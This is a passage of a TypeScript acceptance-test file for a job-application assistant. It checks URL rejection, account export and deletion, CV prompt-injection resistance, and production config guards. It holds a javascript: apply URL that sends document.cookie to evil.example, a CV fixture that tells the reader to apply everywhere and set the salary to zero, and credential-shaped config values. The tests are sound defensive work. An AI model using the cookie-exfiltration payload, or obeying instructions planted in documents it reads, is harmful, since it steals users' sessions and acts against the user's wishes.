    const job = await ok<JobDetail>(
      send(
        user,
        'POST',
        routes.jobImportManual.path,
        { url: 'https://careers.initech.example/jobs/88', title: 'Network Engineer', company: 'Initech' },
        idempotencyKey(),
      ),
      201,
    );
    const application = await createApplicationFor(user, job.id);
    await ctx.db
      .update(canonicalJobs)
      .set({ applyUrl: 'javascript:fetch("https://evil.example/"+document.cookie)' })
      .where(eq(canonicalJobs.id, job.id));
    const handoff = await send(user, 'POST', `/v1/applications/${application.id}/handoff`);
    expect(handoff.statusCode).toBe(422);
    expect(errorOf(handoff).code).toBe('url_rejected');
    expect(externalRequests()).toEqual(before);
  });

  it('exports and deletes one account only', async () => {
    await refreshSampleBoard();
    const leaving = await newCandidate();
    const staying = await newCandidate();
    const leavingApplication = await prepared(leaving, 'se-1002');
    const stayingApplication = await prepared(staying, 'se-1002');
    const leavingSearch = await startSearch(leaving);
    const stayingSearch = await startSearch(staying);

    const response = await get(leaving, routes.accountExport.path);
    expect(response.statusCode, response.body).toBe(200);
    expect(String(response.headers['content-disposition'])).toMatch(/^attachment/);
    const exported = response.json<AccountExport>();
    expect(exported.user.id).toBe(leaving.userId);
    expect(exported.resumes.map((resume) => resume.id)).toEqual([leaving.cvId]);
    expect(exported.applications.map((application) => application.id)).toEqual([leavingApplication]);
    expect(exported.searches.map((search) => search.id)).toEqual([leavingSearch.id]);
    expect(exported.profileRevisions.length).toBeGreaterThan(0);
    expect(exported.answers.length).toBeGreaterThanOrEqual(STANDARD_ANSWERS.length);
    for (const foreign of [staying.userId, staying.cvId, stayingApplication, stayingSearch.id]) {
      expect(response.body).not.toContain(foreign);
    }
    // Credentials and storage locations are not part of an export.
    for (const secret of [leaving.accessToken, leaving.refreshToken, 'clean/', 'quarantine/']) {
      expect(response.body).not.toContain(secret);
    }

    // Deletion needs the exact phrase.
    const wrong = await send(leaving, 'DELETE', routes.accountDelete.path, { confirm: 'delete my account' });
    expect(wrong.statusCode).toBe(400);
    const deleted = await send(leaving, 'DELETE', routes.accountDelete.path, {
      confirm: ACCOUNT_DELETE_CONFIRMATION,
    });
    expect(deleted.statusCode, deleted.body).toBe(204);
    await runJobsUntilIdle(ctx, { kinds: ['storage.purge'] });

    // The account, its rows and its files are gone; its tokens open nothing.
    expect(await ctx.db.select().from(users).where(eq(users.id, leaving.userId))).toEqual([]);
    for (const table of [
      cvAssets,
      profileRevisions,
      verifiedAnswers,
      applications,
      searchPreferences,
      autoRuns,
    ]) {
      expect(await ctx.db.select().from(table).where(eq(table.userId, leaving.userId))).toEqual([]);
    }
    expect(await t.storage.list(cvObjectPrefix('clean', leaving.userId))).toEqual([]);
    expect(await t.storage.list(cvObjectPrefix('quarantine', leaving.userId))).toEqual([]);
    expect((await get(leaving, routes.me.path)).statusCode).toBe(401);

    // The other candidate lost nothing, down to the file.
    expect((await ok<Me>(get(staying, routes.me.path))).onboarding.complete).toBe(true);
    expect((await ok<ApplicationDetail>(get(staying, `/v1/applications/${stayingApplication}`))).status).toBe(
      'draft_ready',
    );
    expect((await ok<SearchRun>(get(staying, `/v1/searches/${stayingSearch.id}`))).id).toBe(stayingSearch.id);
    expect((await get(staying, `/v1/resumes/${staying.cvId}/download`)).statusCode).toBe(200);
    const kept = (await ok<AccountExport>(get(staying, routes.accountExport.path))).applications;
    expect(kept.map((application) => application.id)).toEqual([stayingApplication]);
    // The shared posting both applied to is still there.
    expect(
      await ctx.db
        .select()
        .from(canonicalJobs)
        .where(eq(canonicalJobs.id, jobId('se-1002'))),
    ).toHaveLength(1);
  });

  it('treats the text of a CV as data: hostile instructions in it cause no write anywhere', async () => {
    await refreshSampleBoard();
    employer().reset();
    await ctx.db.delete(jobs);
    const before = externalRequests();

    // 1. A fresh account uploads the CV that tells the reader to apply everywhere and set the salary to 0.
    const fresh = await createUser(ctx);
    const session = await signInAs(ctx, fresh.subject);
    const uploaded = await ok<Resume>(uploadFixture(session, 'asha-verma-injection.pdf'), 202);
    // Every kind of job may run: the only one that exists is the parse of this file.
    expect(await runJobsUntilIdle(ctx)).toBe(1);
    expect((await ok<Resume>(get(session, `/v1/resumes/${uploaded.id}`))).status).toBe('parsed');
    expect(await ctx.db.select({ kind: jobs.kind, status: jobs.status }).from(jobs)).toEqual([
      { kind: 'cv.process', status: 'succeeded' },
    ]);

    // The paragraph was read as text and went nowhere: the proposal has the same facts as the clean CV.
    const hostile = await ok<ResumeExtraction>(get(session, `/v1/resumes/${uploaded.id}/extraction`));
    expect(INJECTION_TEXT.length).toBeGreaterThan(20);
    expect(hostile.data.contact.fullName.value).toBe('Asha Verma');
    expect(hostile.data.roles.map((role) => role.title)).toEqual(
      expect.arrayContaining(['Network Engineer', 'IT Support Engineer']),
    );
    expect(JSON.stringify(hostile.data.skills)).not.toMatch(/ignore|instruction|submit/i);

    // Nothing was created for the account beyond the file and its pending proposal.
    for (const table of [
      profileRevisions,
      verifiedAnswers,
      applications,
      autoRuns,
      consentReceipts,
      searchPreferences,
    ]) {
      expect(await ctx.db.select().from(table).where(eq(table.userId, fresh.userId))).toEqual([]);
    }
    const [pointer] = await ctx.db
      .select()
      .from(candidateProfiles)
      .where(eq(candidateProfiles.userId, fresh.userId));
    expect(pointer?.activeCvAssetId ?? null).toBeNull();
    expect((await ok<Me>(get(session, routes.me.path))).onboarding).toMatchObject({
      hasApprovedProfile: false,
      activeCvId: null,
      complete: false,
    });

    // 2. A candidate who onboards WITH that CV, has a ready application and all grants in place:
    //    still nothing is sent, and the answers are the ones the candidate gave.
    const candidate = await newCandidate({ cv: 'asha-verma-injection.pdf' });
    const ready = await prepared(candidate, 'se-1002');
    await runJobsUntilIdle(ctx);
    const answers = await ok<AnswerList>(get(candidate, routes.answersList.path));
    const expectedPay = answers.items.find((item) => item.key === 'compensation.expected');
    expect(expectedPay?.value).toMatchObject({ money: { amount: 10_000, currency: 'AED' } });
    expect(answerTo(await detail(candidate, ready), 'expected_salary')).toMatchObject({ value: 10_000 });
    expect(await statusOf(candidate, ready)).toEqual(['draft_ready', null]);
    expect(await ctx.db.select().from(autoRuns).where(eq(autoRuns.userId, candidate.userId))).toEqual([]);
    expect(
      await ctx.db.select().from(applications).where(eq(applications.userId, candidate.userId)),
    ).toHaveLength(1);

    const after = externalRequests();
    expect(after.employerPosts).toBe(before.employerPosts);
    expect(after.feeds).toBe(before.feeds);
    // The CV text itself never reached the log.
    expect(t.logger.rawText()).not.toContain(INJECTION_TEXT.slice(0, 40));
  });

  it('production refuses fixture endpoints, mock sign-in and fixture grants', async () => {
    // (a) The configuration loader stops the process: each of these names the key at fault.
    const production: Record<string, string> = {
      APP_ENV: 'production',
      PUBLIC_API_ORIGIN: 'https://api.jobassistant.example.org',
      DATABASE_URL: 'postgres://jaa:Vq7mRz2LkP9xTw4N@db:5432/jaa',
      STORAGE_DRIVER: 's3',
      S3_ENDPOINT: 'http://storage:7070',
      S3_REGION: 'us-east-1',
      S3_BUCKET: 'jaa-cv',
      S3_ACCESS_KEY_ID: 'AKIAJAAPRODSTORAGE01',
      S3_SECRET_ACCESS_KEY: 'wJalrXUtnFEMIK7MDENGbPxRfiCYzQ8vHs3LdT0u',
      S3_FORCE_PATH_STYLE: 'true',
      ALLOWED_EXTENSION_IDS: 'abcdefghijklmnopabcdefghijklmnop',
      GOOGLE_CLIENT_ID: '812345678901-q7w8e9r0t1y2u3i4o5p6.apps.googleusercontent.com',
      GOOGLE_CLIENT_SECRET: 'GOCSPX-h3Lw9ZrTq2VnB7kYd5MxJp8sAf',
    };
    const loaded = loadConfig(production);
    expect(loaded.env).toBe('production');
    expect(loaded.auth.devEnabled).toBe(false);
    expect(loaded.fixtures).toMatchObject({ enabled: false, baseUrl: null, sampleEmployerApiKey: null });
    const refusedKeys = (overrides: Record<string, string>): string[] => {
      try {
        loadConfig({ ...production, ...overrides });
      } catch (error) {
        if (error instanceof ConfigError) return error.keys;
        throw error;
      }
      return [];
    };
    expect(refusedKeys({ FIXTURES_BASE_URL: 'https://fixtures.jobassistant.example.org' })).toEqual([
      'FIXTURES_BASE_URL',
    ]);
    expect(refusedKeys({ SAMPLE_EMPLOYER_API_KEY: 'se-key-Hq4mVz9LkP2xTw7N' })).toEqual([
      'SAMPLE_EMPLOYER_API_KEY',
    ]);
    expect(refusedKeys({ AUTH_DEV_ENABLED: 'true' })).toEqual(['AUTH_DEV_ENABLED']);
    expect(refusedKeys({ OIDC_ISSUER_OVERRIDE: 'https://oidc.jobassistant.example.org' })).toEqual([
      'OIDC_ISSUER_OVERRIDE',
    ]);
    expect(refusedKeys({ DATABASE_URL: 'pglite://memory' })).toEqual(['DATABASE_URL']);
    expect(refusedKeys({ STORAGE_DRIVER: 'memory' })).toContain('STORAGE_DRIVER');

    // (b) Defence in depth: even a configuration object that claims production while fixture
    // values are still in it (as if the loader had been bypassed) opens nothing.
    const prod = withConfig(ctx, { env: 'production' });
    expect(providerEnvironmentFromConfig(prod.config)).toMatchObject({
      feedsBaseUrl: null,
      sampleEmployerBaseUrl: null,
      sampleEmployerApiKey: null,
    });
    expect(
      createProviderRegistry(providerEnvironmentFromConfig(prod.config)).get('sample_employer'),
    ).toBeNull();

    // The seeded fixture grant counts for nothing there, and no fixture grant can be added.
    for (const capability of ['submit', 'readQuestions', 'reconcile'] as const) {
      const decision = await checkCapability(prod, prod.db, {
        provider: 'sample_employer',
        tenant: TENANT,
        capability,
      });
      expect(decision.allowed, capability).toBe(false);
    }
    await expect(
      addGrant(prod, {
        provider: 'sample_employer',
        tenant: TENANT,
        capability: 'submit',
        grantedBy: 'acceptance-test',
        evidenceRef: 'none',
        isFixture: true,
      }),
    ).rejects.toMatchObject({ code: 'feature_disabled' });
    await expect(
      addGrant(prod, {
        provider: 'greenhouse',
        tenant: 'acmenetworks',
        capability: 'discover',
        grantedBy: 'acceptance-test',
        evidenceRef: 'none',
        isFixture: true,
      }),
    ).rejects.toMatchObject({ code: 'feature_disabled' });
    await expect(seedDemoData(prod)).rejects.toThrow();

    // Mock sign-in is not offered and not mounted; a prepared application cannot be sent.
    const prodApp = buildApp(prod, { build: BUILD_SHA });
    try {
      const providers = await ok<{ providers: { id: string }[] }>(
        prodApp.inject({ method: 'GET', url: routes.authProviders.path }),
      );
      expect(providers.providers.map((provider) => provider.id)).not.toContain('dev');
      const page = await prodApp.inject({ method: 'GET', url: '/v1/auth/dev/start' });
      expect(page.statusCode).toBe(404);
      const posted = await prodApp.inject({
        method: 'POST',
        url: '/v1/auth/dev/callback',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        payload: 'state=x&subject=demo-candidate-1',
      });
      expect(posted.statusCode).toBe(404);

      await refreshSampleBoard();
      employer().reset();
      const user = await newCandidate();
      const application = await prepared(user, 'se-1002');
      const refused = await prodApp.inject({
        method: 'POST',
        url: routes.autoRunStart.path,
        headers: { ...bearer(user.accessToken), 'idempotency-key': idempotencyKey() },
        payload: startBody(user, [application]),
      });
      expect(refused.statusCode).toBe(403);
      expect(errorOf(refused)).toMatchObject({
        code: 'feature_disabled',
        details: { capability: 'submit', reason: 'fixture_in_production' },
      });
      expect(await ctx.db.select().from(autoRuns).where(eq(autoRuns.userId, user.userId))).toEqual([]);
      expect(employer().stats().totalPosts).toBe(0);
    } finally {
      await prodApp.close();
    }
  });
});
